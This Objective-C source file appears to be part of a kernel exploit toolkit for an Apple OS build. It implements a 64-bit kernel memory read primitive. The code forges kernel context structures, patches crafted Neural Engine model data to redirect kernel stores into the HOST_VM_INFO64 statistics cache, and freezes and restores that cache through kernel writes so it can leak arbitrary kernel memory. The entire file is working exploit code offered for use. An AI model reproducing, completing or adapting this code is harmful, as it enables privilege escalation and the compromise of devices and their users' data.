#import "krw_internal.h"

#import <mach/mach_host.h>
#import <string.h>
#import <unistd.h>

static const NSUInteger kHostVMInfo64PrimeCalls = 16;

_Static_assert(sizeof(vm_statistics64_data_t) == 0x1a0,
               "24B156 HOST_VM_INFO64 layout changed");
_Static_assert(HOST_VM_INFO64_COUNT == 0x68,
               "24B156 HOST_VM_INFO64 count changed");

static BOOL UsesComposedExactWrite(const KRWTarget *target) {
    return target && target->transientZeroWrite;
}

static BOOL UsesNativeReadCarrier(const KRWTarget *target) {
    return target &&
        target->readCarrierKind == KRWReadCarrierNative;
}

static NSData *HostVMInfo64Copy(NSUInteger calls,
                                kern_return_t *lastReturn,
                                mach_msg_type_number_t *lastCount) {
    if (calls == 0) calls = 1;
    vm_statistics64_data_t stats = {0};
    kern_return_t result = KERN_FAILURE;
    mach_msg_type_number_t count = 0;
    for (NSUInteger index = 0; index < calls; ++index) {
        memset(&stats, 0, sizeof(stats));
        count = HOST_VM_INFO64_COUNT;
        result = host_statistics64(mach_host_self(), HOST_VM_INFO64,
                                   (host_info64_t)&stats, &count);
        if (result != KERN_SUCCESS || count != HOST_VM_INFO64_COUNT) break;
    }
    if (lastReturn) *lastReturn = result;
    if (lastCount) *lastCount = count;
    if (result != KERN_SUCCESS || count != HOST_VM_INFO64_COUNT) return nil;
    return [NSData dataWithBytes:&stats length:sizeof(stats)];
}

static BOOL NativeReadCarrierMatchesTarget(
    NSData *source,
    const KRWTarget *target,
    const KRWHWXNativeReadLayout *layout) {
    if (!target || !layout || !layout->vectorCapacityRecords) return NO;
    const uint32_t expectedPlanes[KRWHWXNativeReadMapCount] = {
        target->readSinkLowPlane, 251,
        target->readSinkHighPlane, 252,
    };
    uint32_t groupSymbol = 0;
    for (NSUInteger index = 0;
         index < KRWHWXNativeReadMapCount; ++index) {
        NSUInteger map = layout->mapFileOffsets[index];
        if (map > source.length || 0xdc > source.length - map) return NO;
        uint32_t mapType = KRWRead32(source, map + 0x34);
        uint32_t family = mapType >> 16;
        uint32_t mapGroup = KRWRead32(source, map + 0xd8);
        if (KRWRead32(source, map + 0x24) != 4 ||
            (family != 6 && family != 8) ||
            KRWRead32(source, map + 0x64) != expectedPlanes[index] ||
            KRWRead32(source, map + 0x9c) != 0 ||
            KRWRead32(source, map + 0xb8) != 0 ||
            (index && mapGroup != groupSymbol)) {
            return NO;
        }
        groupSymbol = mapGroup;
    }
    return YES;
}

static BOOL PatchNativeReadCarrier(NSData *source,
                                      NSMutableData *model,
                                      const KRWTarget *target,
                                      const KRWHWXNativeReadLayout *layout,
                                      uint64_t relay,
                                      uint64_t context) {
    if (!NativeReadCarrierMatchesTarget(source, target, layout)) {
        return NO;
    }
    uint32_t assignments[KRWHWXNativeReadMapCount] = {
        (uint32_t)relay,
        (uint32_t)context,
        (uint32_t)(relay >> 32),
        (uint32_t)(context >> 32),
    };
    for (NSUInteger index = 0;
         index < KRWHWXNativeReadMapCount; ++index) {
        NSUInteger map = layout->mapFileOffsets[index];
        if (!KRWWrite32(model, map + 0x9c, assignments[index])) return NO;
    }
    return YES;
}

static BOOL GenericReadCarrierMatchesTarget(
    NSData *source,
    const KRWTarget *target,
    const KRWHWXGenericReadLayout *layout) {
    if (!source || !target || !layout ||
        layout->sourceRunLength < KRWHWXGenericReadPromotedMapCount ||
        !layout->vectorCapacityRecords ||
        layout->commonInputIndex >= layout->vectorCapacityRecords ||
        target->readSinkLowPlane == UINT32_MAX ||
        target->readSinkHighPlane != target->readSinkLowPlane + 1) {
        return NO;
    }

    uint32_t promotedSymbols[KRWHWXGenericReadPromotedMapCount] = {0};
    for (NSUInteger index = 0;
         index < KRWHWXGenericReadPromotedMapCount; ++index) {
        NSUInteger map = layout->promotedMapFileOffsets[index];
        NSUInteger prefixRelocation =
            layout->promotedPrefixRelocationFileOffsets[index];
        NSUInteger groupRelocation =
            layout->promotedGroupRelocationFileOffsets[index];
        if (map > source.length || 0xdc > source.length - map ||
            prefixRelocation > source.length ||
            8 > source.length - prefixRelocation ||
            groupRelocation > source.length ||
            8 > source.length - groupRelocation) {
            return NO;
        }
        uint32_t prefixSymbol = KRWRead32(source, map + 0x58);
        uint32_t groupSymbol = KRWRead32(source, map + 0xd8);
        uint32_t assignment = KRWRead32(source, map + 0x9c);
        if (KRWRead32(source, map + 0x24) != 4 ||
            KRWRead32(source, map + 0x34) != 0x00060001 ||
            prefixSymbol != groupSymbol || assignment == 0 ||
            KRWRead32(source, map + 0xb8) != assignment ||
            KRWRead32(source, prefixRelocation + 4) !=
                (0x0d000000U | prefixSymbol) ||
            KRWRead32(source, groupRelocation + 4) !=
                (0x0d000000U | groupSymbol)) {
            return NO;
        }
        promotedSymbols[index] = groupSymbol;
    }
    if (promotedSymbols[0] == promotedSymbols[1] ||
        promotedSymbols[0] == layout->commonSymbol ||
        promotedSymbols[1] == layout->commonSymbol) {
        return NO;
    }

    const uint32_t expectedTypes[KRWHWXGenericReadCommonMapCount] = {
        0x00080002, 0x00080001,
    };
    uint32_t commonLowPlane = 0;
    for (NSUInteger index = 0;
         index < KRWHWXGenericReadCommonMapCount; ++index) {
        NSUInteger map = layout->commonMapFileOffsets[index];
        if (map > source.length || 0xdc > source.length - map ||
            KRWRead32(source, map + 0x24) != 4 ||
            KRWRead32(source, map + 0x34) != expectedTypes[index] ||
            KRWRead32(source, map + 0x58) != layout->commonSymbol ||
            KRWRead32(source, map + 0xd8) != layout->commonSymbol ||
            KRWRead32(source, map + 0xb8) != 0) {
            return NO;
        }
        uint32_t plane = KRWRead32(source, map + 0x64);
        if (index == 0) {
            commonLowPlane = plane;
        } else if (commonLowPlane == UINT32_MAX ||
                   plane != commonLowPlane + 1) {
            return NO;
        }
    }
    return YES;
}

static BOOL PatchGenericReadCarrier(
    NSData *source,
    NSMutableData *model,
    const KRWTarget *target,
    const KRWHWXGenericReadLayout *layout,
    uint64_t relay,
    uint64_t context) {
    if (!GenericReadCarrierMatchesTarget(source, target, layout)) return NO;

    const uint32_t promotedPlanes[KRWHWXGenericReadPromotedMapCount] = {
        target->readSinkLowPlane, target->readSinkHighPlane,
    };
    const uint32_t promotedAssignments[KRWHWXGenericReadPromotedMapCount] = {
        (uint32_t)relay, (uint32_t)(relay >> 32),
    };
    for (NSUInteger index = 0;
         index < KRWHWXGenericReadPromotedMapCount; ++index) {
        NSUInteger map = layout->promotedMapFileOffsets[index];
        if (!KRWWrite32(model, map + 0x34, 0x00080001) ||
            !KRWWrite32(model, map + 0x58, layout->commonSymbol) ||
            !KRWWrite32(model, map + 0x64, promotedPlanes[index]) ||
            !KRWWrite32(model, map + 0x9c, promotedAssignments[index]) ||
            !KRWWrite32(model, map + 0xb8, 0) ||
            !KRWWrite32(model, map + 0xd8, layout->commonSymbol) ||
            !KRWWrite32(model,
                layout->promotedPrefixRelocationFileOffsets[index] + 4,
                0x0d000000U | layout->commonSymbol) ||
            !KRWWrite32(model,
                layout->promotedGroupRelocationFileOffsets[index] + 4,
                0x0d000000U | layout->commonSymbol)) {
            return NO;
        }
    }

    const uint32_t commonPlanes[KRWHWXGenericReadCommonMapCount] = {251, 252};
    const uint32_t commonAssignments[KRWHWXGenericReadCommonMapCount] = {
        (uint32_t)context, (uint32_t)(context >> 32),
    };
    for (NSUInteger index = 0;
         index < KRWHWXGenericReadCommonMapCount; ++index) {
        NSUInteger map = layout->commonMapFileOffsets[index];
        if (!KRWWrite32(model, map + 0x64, commonPlanes[index]) ||
            !KRWWrite32(model, map + 0x9c, commonAssignments[index]) ||
            !KRWWrite32(model, map + 0xb8, 0)) {
            return NO;
        }
    }
    return YES;
}

static BOOL RelayBytesEqual(NSData *left, NSData *right,
                            size_t expectedSize) {
    return left.length == expectedSize && right.length == expectedSize &&
        [left isEqualToData:right];
}

@interface KRWContext (ANEReadPrivate)
- (BOOL)prepareReadContextForTarget:(uint64_t)address
                              error:(NSError **)error;
@end

@implementation KRWContext (ANERead)

#pragma mark - Read relay

- (BOOL)prepareReadContextForTarget:(uint64_t)address
                              error:(NSError **)error {
    uint64_t targetEnd = 0;
    if (!KRWIsCanonicalKernelAddress(address) || (address & 3) || address < 0x40 ||
        __builtin_add_overflow(address, 0x30ULL, &targetEnd) ||
        !KRWIsCanonicalKernelAddress(targetEnd)) {
        return [self fail:[NSString stringWithFormat:
            @"ANE read target is not a canonical guarded address: %@",
            KRWHex64(address)]
                         code:30 error:error];
    }

    uint64_t f = self.scratchAddress;
    uint64_t childA = f + KRWScratchChildAOffset;
    uint64_t childB = f + KRWScratchChildBOffset;
    const BOOL nativeReadCarrier = UsesNativeReadCarrier(&_target);
    uint64_t aux = f + KRWScratchAuxOffset;
    uint64_t counter = _target.traceRingCounter + self.slide;
    uint64_t envelope = address - 0x40;
    uint64_t scratchEnd = 0;
    uint64_t staticScratchEnd = 0;
    uint64_t readEnd = 0;
    uint64_t childEnd = 0;
    const BOOL hasPostObjectLink =
        _target.readPostObjectLinkOffset != 0;
    const BOOL resetTraceCounter =
        !__builtin_add_overflow(_target.scratchBase,
                                _target.scratchSize,
                                &staticScratchEnd) &&
        _target.scratchBase < _target.traceRingCounter &&
        staticScratchEnd > _target.traceRingBase;
    if (nativeReadCarrier) {
        uint64_t relay = 0;
        uint64_t relayEnd = 0;
        if (__builtin_add_overflow(_target.hostVMInfo64DataBase,
                                   self.slide, &relay) ||
            __builtin_add_overflow(relay, _target.hostVMInfo64Size,
                                   &relayEnd) ||
            __builtin_add_overflow(relay, 0x28ULL, &aux) ||
            aux + 0x4c > relayEnd) {
            return [self fail:@"H11 read-gate relay is outside HOST_VM_INFO64"
                             code:31 error:error];
        }
    }
    if (hasPostObjectLink &&
        ((_target.readPostObjectLinkOffset & 7) != 0 ||
         _target.readPostObjectLinkOffset >
             KRWReadAuxLinkOffset - 2 * sizeof(uint64_t))) {
        return [self fail:@"target read post-object pair is outside the forged context"
                         code:31 error:error];
    }
    if (__builtin_add_overflow(f, _target.scratchSize, &scratchEnd) ||
        __builtin_add_overflow(f, 0x2758ULL, &readEnd) ||
        __builtin_add_overflow(f, 0x6faULL, &childEnd) ||
        readEnd > scratchEnd || childEnd > scratchEnd) {
        return [self fail:@"forged context exceeds pinned writable scratch"
                         code:31 error:error];
    }
    if (_readContextReady) {
        if (resetTraceCounter) {
            if (![self zero64AtAddress:counter error:error]) return NO;
        }
        if (_readContextEnvelope != envelope) {
            if (hasPostObjectLink) {
                uint64_t postObjectLink =
                    f + _target.readPostObjectLinkOffset;
                if (![self composedWrite64AtAddress:
                        postObjectLink + sizeof(uint64_t)
                                               value:envelope
                                               error:error]) return NO;
            }
            if (![self composedWrite64AtAddress:f + KRWReadEnvelopeOffset
                                           value:envelope
                                           error:error]) return NO;
            _readContextEnvelope = envelope;
        }
        return YES;
    }

    // Targets that still place scratch in the graphics trace tail reset its
    // index first. H11 uses kernel linker padding, so it must not mutate that
    // unrelated live trace state. Only fields proven reachable from the
    // ca6d24 success path are written after this point.
    if (resetTraceCounter) {
        if (![self zero64AtAddress:counter error:error]) return NO;
    }
    const uint64_t zeroFields[] = {
        f + 0xa0, f + 0xb0, f + 0xf0, f + 0x218, f + 0x238,
        childA + 0x198,
        childB + 0x40, childB + 0x60,
        aux + 0xa0, aux + 0xa8,
    };
    // H12's native zero carrier is transient: after the store, its successful
    // completion can republish small parser values into the target. The exact
    // build's linker tail is zero-filled by the Mach-O loader and has no
    // runtime owner, so preserve those zeros instead of "arming" them with a
    // carrier that would turn a post-copy null check into a bad pointer.
    const NSUInteger zeroFieldCount = nativeReadCarrier ? 0 :
        sizeof(zeroFields) / sizeof(zeroFields[0]);
    for (NSUInteger i = 0; i < zeroFieldCount; ++i) {
        if (![self zero64AtAddress:zeroFields[i] error:error]) return NO;
    }
    if (![self composedWrite64AtAddress:f + 0x28 value:childA error:error]) return NO;
    if (![self composedWrite64AtAddress:f + 0x30 value:childB error:error]) return NO;
    if (!nativeReadCarrier) {
        if (![self composedWrite64AtAddress:aux + 0x48
                                       value:0x100 error:error]) return NO;
    }
    if (hasPostObjectLink) {
        uint64_t postObjectLink = f + _target.readPostObjectLinkOffset;
        if (![self composedWrite64AtAddress:postObjectLink
                                       value:aux error:error]) return NO;
        if (![self composedWrite64AtAddress:postObjectLink + sizeof(uint64_t)
                                       value:envelope error:error]) return NO;
    }
    _exactDescriptorVectorNeedsRepair = YES;
    if (![self composedWrite64AtAddress:f + KRWReadAuxLinkOffset
                                   value:aux error:error]) return NO;
    if (![self composedWrite64AtAddress:f + KRWReadEnvelopeOffset
                                   value:envelope error:error]) return NO;
    _readContextEnvelope = envelope;
    _readContextReady = YES;
    return YES;
}

- (BOOL)aneRead64AtAddress:(uint64_t)address
                     value:(uint64_t *)value
                     error:(NSError **)error {
    if (!self.ready && ![self initializeWithError:error]) return NO;
    if (![self prepareReadContextForTarget:address error:error]) return NO;
    const BOOL nativeReadCarrier =
        UsesNativeReadCarrier(&_target);
    if ((nativeReadCarrier &&
         (!_nativeReadLayoutReady ||
          !NativeReadCarrierMatchesTarget(
              _readTemplate, &_target, &_nativeReadLayout))) ||
        (!nativeReadCarrier &&
         (!_genericReadLayoutReady ||
          !GenericReadCarrierMatchesTarget(
              _readTemplate, &_target, &_genericReadLayout)))) {
        return [self fail:@"read template scalar mismatch" code:32 error:error];
    }

    uint64_t relay = 0;
    uint64_t control = 0;
    uint64_t relayEnd = 0;
    uint64_t imageEnd = 0;
    if (__builtin_add_overflow(_target.hostVMInfo64DataBase, self.slide,
                               &relay) ||
        __builtin_add_overflow(_target.hostVMInfo64ControlBase, self.slide,
                               &control) ||
        __builtin_add_overflow(relay, _target.hostVMInfo64Size, &relayEnd) ||
        __builtin_add_overflow(self.runtimeKernelBase, _target.imageSize,
                               &imageEnd) ||
        relay < 0x48 || relayEnd > imageEnd || control < self.runtimeKernelBase ||
        control + 0x18 > imageEnd) {
        return [self fail:@"HOST_VM_INFO64 relay address invariant failed"
                         code:33 error:error];
    }
    // Keep every store through the derived result register inside the owned
    // HOST_VM_INFO64 snapshot. The ANE resolver finds either saved x27 at
    // planes 235/236 or saved x26 at planes 237/238. Both paths place the
    // returned halves at +0x48 and +0x90.
    uint64_t forgedReadSink = relay;
    uint32_t readSinkLowPlane = _target.readSinkLowPlane;
    uint32_t readSinkHighPlane = _target.readSinkHighPlane;
    if (readSinkHighPlane != readSinkLowPlane + 1 ||
        (readSinkLowPlane != 235 && readSinkLowPlane != 237)) {
        return [self fail:@"target read sink planes are unsupported"
                         code:34 error:error];
    }

    NSMutableData *model = [_readTemplate mutableCopy];
    BOOL patched = NO;
    if (nativeReadCarrier) {
        // The exact-build carrier must keep four m00 records adjacent. The
        // target match above also rejects the unsafe immediate-frame
        // 87/88/103/104 layout.
        patched = PatchNativeReadCarrier(
            _readTemplate, model, &_target, &_nativeReadLayout,
            forgedReadSink, self.scratchAddress);
    } else {
        patched = PatchGenericReadCarrier(
            _readTemplate, model, &_target, &_genericReadLayout,
            forgedReadSink, self.scratchAddress);
    }
    if (!patched) return [self fail:@"read model patch failed" code:34 error:error];

    // Sixteen back-to-back calls exceed the kernel's observed 2..10 request
    // cap. The returned bytes therefore equal slot 1's static cache. Freeze
    // its rate-limit bookkeeping before redirecting the backing pointer.
    kern_return_t hostReturn = KERN_FAILURE;
    mach_msg_type_number_t hostCount = 0;
    NSData *primeSnapshot = HostVMInfo64Copy(kHostVMInfo64PrimeCalls,
                                             &hostReturn, &hostCount);
    if (!primeSnapshot) {
        return [self fail:[NSString stringWithFormat:
            @"HOST_VM_INFO64 prime failed kr=0x%x count=%u",
            hostReturn, hostCount] code:35 error:error];
    }

    NSError *freezeError = nil;
    BOOL freezeLast = [self write64MaxAtAddress:control
                                          value:UINT64_MAX
                                          error:&freezeError];
    BOOL freezeCurrent = freezeLast &&
        [self write64MaxAtAddress:control + 8 value:0x100
                            error:&freezeError];
    if (!freezeCurrent) {
        [self zero64AtAddress:control + 8 error:nil];
        [self zero64AtAddress:control error:nil];
        return [self fail:[NSString stringWithFormat:
            @"HOST_VM_INFO64 cache freeze failed: %@",
            freezeError.localizedDescription ?: @"unknown"]
                         code:36 error:error];
    }

    // Take the restore baseline after the control record is frozen.
    NSData *relayBefore = HostVMInfo64Copy(1, &hostReturn, &hostCount);
    if (!relayBefore) {
        [self zero64AtAddress:control + 8 error:nil];
        [self zero64AtAddress:control error:nil];
        return [self fail:[NSString stringWithFormat:
            @"HOST_VM_INFO64 frozen baseline failed kr=0x%x count=%u",
            hostReturn, hostCount] code:37 error:error];
    }
    if (nativeReadCarrier) {
        // The H11 consumer reads its admission count from aux + 0x48. Point
        // aux at the owned relay's naturally zero +0x70 word, which is part
        // of the stable HOST_VM_INFO64 snapshot, rather than relying on an
        // unobservable write into the forged context.
        uint32_t gateCount = KRWRead32(relayBefore, 0x70);
        if (gateCount > 0x100) {
            [self zero64AtAddress:control + 8 error:nil];
            [self zero64AtAddress:control error:nil];
            return [self fail:@"H11 read-gate count exceeds 0x100"
                             code:37 error:error];
        }
    }
    NSError *transportError = nil;
    KRWModelLoadResult *result = [_transport loadModelData:model
        operation:KRWModelOperationRead
        error:&transportError];

    kern_return_t copyoutReturn = KERN_FAILURE;
    mach_msg_type_number_t copyoutCount = 0;
    NSData *relayAfter = HostVMInfo64Copy(1, &copyoutReturn, &copyoutCount);
    uint64_t decoded = relayAfter ?
        ((uint64_t)KRWRead32(relayAfter, 0x90) << 32) |
            KRWRead32(relayAfter, 0x48) : 0;

    // Bounded disassembly shows six potentially touched 8-byte words relative
    // to the derived result sink: +0, +0x48, +0x90, +0xa0, +0xa8 and +0xc0.
    // Snapshot and restore all six even when an invocation preserves one.
    // Restore result-bearing words last. On H18 a later ANE cleanup load can
    // republish the combined high/count word at +0x90 while the metadata
    // restores are still running; no model load follows the final +0x90
    // restore before the frozen-cache verification snapshot.
    const NSUInteger restoreOffsets[] = {0, 0xa0, 0xa8, 0xc0, 0x48, 0x90};
    BOOL restoreIssued = YES;
    NSError *firstRestoreError = nil;
    NSData *relayRestored = nil;
    BOOL restoreVerified = NO;
    BOOL resetCurrent = YES;
    BOOL resetLast = YES;
    BOOL controlsRearmed = NO;
    NSError *resetCurrentError = nil;
    NSError *resetLastError = nil;
    const BOOL needsAsyncReadSettle =
        readSinkLowPlane == 237 || UsesComposedExactWrite(&_target);
    // Redirect carriers can complete the read after loadModelData returns.
    // The H12 native carrier also showed late metadata stores after its
    // first composed restore batch. Waiting before any restore prevents
    // that cleanup from republishing owned relay bytes.
    if (needsAsyncReadSettle) {
        usleep(900 * 1000);
    }
    for (NSUInteger i = 0;
         i < sizeof(restoreOffsets) / sizeof(restoreOffsets[0]); ++i) {
        NSUInteger offset = restoreOffsets[i];
        NSError *oneError = nil;
        // Targets without a safe direct-exact graph restore the owned
        // relay through the bounded composed carrier. Redirect carriers need
        // the batch visibility settle below.
        BOOL composedExact = UsesComposedExactWrite(&_target);
        BOOL oneRestored =
                composedExact ?
            [self composedWrite64AtAddress:relay + offset
                                      value:KRWRead64(relayBefore, offset)
                                      error:&oneError] :
            [self write64ExactAtAddress:relay + offset
                                  value:KRWRead64(relayBefore, offset)
                                  error:&oneError];
        if (!oneRestored) {
            restoreIssued = NO;
            if (!firstRestoreError) firstRestoreError = oneError;
        }
    }
    // A composed restore can return before its final stores are visible.
    // The metadata restores have time to land while later restores are
    // issued, but +0x48/+0x90 are last and need their own completion
    // window before comparing the frozen snapshot.
    if (needsAsyncReadSettle) {
        usleep(900 * 1000);
    }
    relayRestored = HostVMInfo64Copy(1, &hostReturn, &hostCount);
    restoreVerified = restoreIssued && relayRestored &&
        RelayBytesEqual(relayBefore, relayRestored,
                        _target.hostVMInfo64Size);
    // A completed read can republish owned lanes after the first restore
    // batch. Compare the snapshot, reapply only differing 8-byte words, and
    // bound the retry count.
    if (needsAsyncReadSettle && restoreIssued && relayRestored &&
        !restoreVerified) {
        for (NSUInteger attempt = 1;
             attempt <= 2 && restoreIssued && !restoreVerified;
             ++attempt) {
            for (NSUInteger i = 0;
                 i < sizeof(restoreOffsets) / sizeof(restoreOffsets[0]);
                 ++i) {
                NSUInteger offset = restoreOffsets[i];
                if (KRWRead64(relayRestored, offset) ==
                    KRWRead64(relayBefore, offset)) continue;
                NSError *oneError = nil;
                BOOL oneRestored = [self composedWrite64AtAddress:
                    relay + offset value:KRWRead64(relayBefore, offset)
                    error:&oneError];
                if (!oneRestored) {
                    restoreIssued = NO;
                    if (!firstRestoreError) firstRestoreError = oneError;
                    break;
                }
            }
            if (!restoreIssued) break;
            usleep(900 * 1000);
            relayRestored = HostVMInfo64Copy(1, &hostReturn, &hostCount);
            restoreVerified = relayRestored &&
                RelayBytesEqual(relayBefore, relayRestored,
                                _target.hostVMInfo64Size);
        }
    }
    resetCurrent = [self zero64AtAddress:control + 8
                                    error:&resetCurrentError];
    resetLast = [self zero64AtAddress:control error:&resetLastError];
    if (nativeReadCarrier && resetCurrent && resetLast) {
        // H12's successful native zero program can finish publishing
        // parser bookkeeping after loadModelData returns. Do not sample
        // the rearmed cache in that completion window.
        usleep(900 * 1000);
    }
    NSData *relayRearmed = resetCurrent && resetLast ?
        HostVMInfo64Copy(1, &hostReturn, &hostCount) : nil;
    controlsRearmed = relayRearmed != nil;
    if (nativeReadCarrier && relayRearmed) {
        // The composed restore loads themselves publish fresh H11
        // bookkeeping into +0xa0/+0xa8/+0xc0.  Those words therefore
        // cannot equal the frozen pre-read snapshot.  Resetting the
        // HOST_VM_INFO64 controls makes the owning subsystem rebuild the
        // relay. Freeze that freshly rebuilt snapshot before comparing:
        // unfrozen vm_statistics64 counters are live and need not remain
        // byte-identical even across adjacent calls.
        NSError *refreshFreezeError = nil;
        BOOL refreshFreezeLast = [self write64MaxAtAddress:control
                                                      value:UINT64_MAX
                                                      error:&refreshFreezeError];
        BOOL refreshFreezeCurrent = refreshFreezeLast &&
            [self write64MaxAtAddress:control + 8 value:0x100
                                error:&refreshFreezeError];
        NSData *relayRearmedCheck = refreshFreezeCurrent ?
            HostVMInfo64Copy(1, &hostReturn, &hostCount) : nil;
        restoreVerified = refreshFreezeCurrent && relayRearmedCheck &&
            RelayBytesEqual(relayRearmed, relayRearmedCheck,
                            _target.hostVMInfo64Size);

        // Leave the shared cache in its normal, unfrozen state even when
        // the comparison failed.
        NSError *finalCurrentError = nil;
        NSError *finalLastError = nil;
        BOOL finalCurrent = [self zero64AtAddress:control + 8
                                            error:&finalCurrentError];
        BOOL finalLast = [self zero64AtAddress:control
                                         error:&finalLastError];
        if (finalCurrent && finalLast) usleep(900 * 1000);
        resetCurrent = resetCurrent && finalCurrent;
        resetLast = resetLast && finalLast;
        controlsRearmed = finalCurrent && finalLast;
        if (!finalCurrent && !resetCurrentError)
            resetCurrentError = finalCurrentError;
        if (!finalLast && !resetLastError)
            resetLastError = finalLastError;
    }

    if (!restoreIssued) {
        return [self fail:[NSString stringWithFormat:
            @"relay restore failed: %@",
            firstRestoreError.localizedDescription ?: @"unknown"]
                         code:38 error:error];
    }
    if (!restoreVerified) {
        return [self fail:@"relay exact-restore verification failed"
                         code:39 error:error];
    }
    if (!resetCurrent || !resetLast || !controlsRearmed) {
        NSError *resetError = resetCurrentError ?: resetLastError;
        return [self fail:[NSString stringWithFormat:
            @"relay control reset failed: %@",
            resetError.localizedDescription ?: @"host_statistics64 rearm failed"]
                         code:40 error:error];
    }
    if (!result) {
        return [self fail:[NSString stringWithFormat:@"read transport failure: %@",
            transportError.localizedDescription ?: @"unknown"]
                         code:41 error:error];
    }
    if (!relayAfter) {
        return [self fail:[NSString stringWithFormat:
            @"HOST_VM_INFO64 copyout failed kr=0x%x count=%u",
            copyoutReturn, copyoutCount] code:42 error:error];
    }
    BOOL completedLoad = !result.exceptionRaised && result.loaded &&
        result.programHandle != 0;
    BOOL relayTouched = NO;
    for (NSUInteger i = 0;
         i < sizeof(restoreOffsets) / sizeof(restoreOffsets[0]); ++i) {
        NSUInteger offset = restoreOffsets[i];
        if (KRWRead64(relayBefore, offset) != KRWRead64(relayAfter, offset)) {
            relayTouched = YES;
            break;
        }
    }
    NSNumber *underlying = [result.loadError.userInfo[
        @"_ANEErrorUnderlyingStatus"] isKindOfClass:NSNumber.class]
        ? result.loadError.userInfo[@"_ANEErrorUnderlyingStatus"] : nil;
    NSNumber *stage = [result.loadError.userInfo[
        @"_ANEErrorLoadStage"] isKindOfClass:NSNumber.class]
        ? result.loadError.userInfo[@"_ANEErrorLoadStage"] : nil;
    BOOL knownReject = result.loadError.code == 6 ||
        ((result.loadError.code == 53 || result.loadError.code == 59) &&
         (underlying.unsignedIntValue == 1 ||
          underlying.unsignedIntValue == 0x13) &&
         (!stage || stage.unsignedIntValue == 4));
    BOOL expectedPostStoreReject = relayTouched && !result.exceptionRaised &&
        !result.loaded && result.programHandle == 0 && result.loadError &&
        [result.loadError.domain isEqualToString:
            @"com.apple.appleneuralengine"] && knownReject;
    if (!completedLoad && !expectedPostStoreReject) {
        return [self fail:[NSString stringWithFormat:
            @"kread64 rejected: loaded=%d handle=%llu low=0x%08x high=0x%08x metadata=%u/%u error=%@",
            result.loaded, result.programHandle, KRWRead32(relayAfter, 0x48),
            KRWRead32(relayAfter, 0x90), result.numInputs, result.numOutputs,
            result.errorChain ?: @"none"] code:43 error:error];
    }

    if (value) *value = decoded;
    return YES;
}

@end
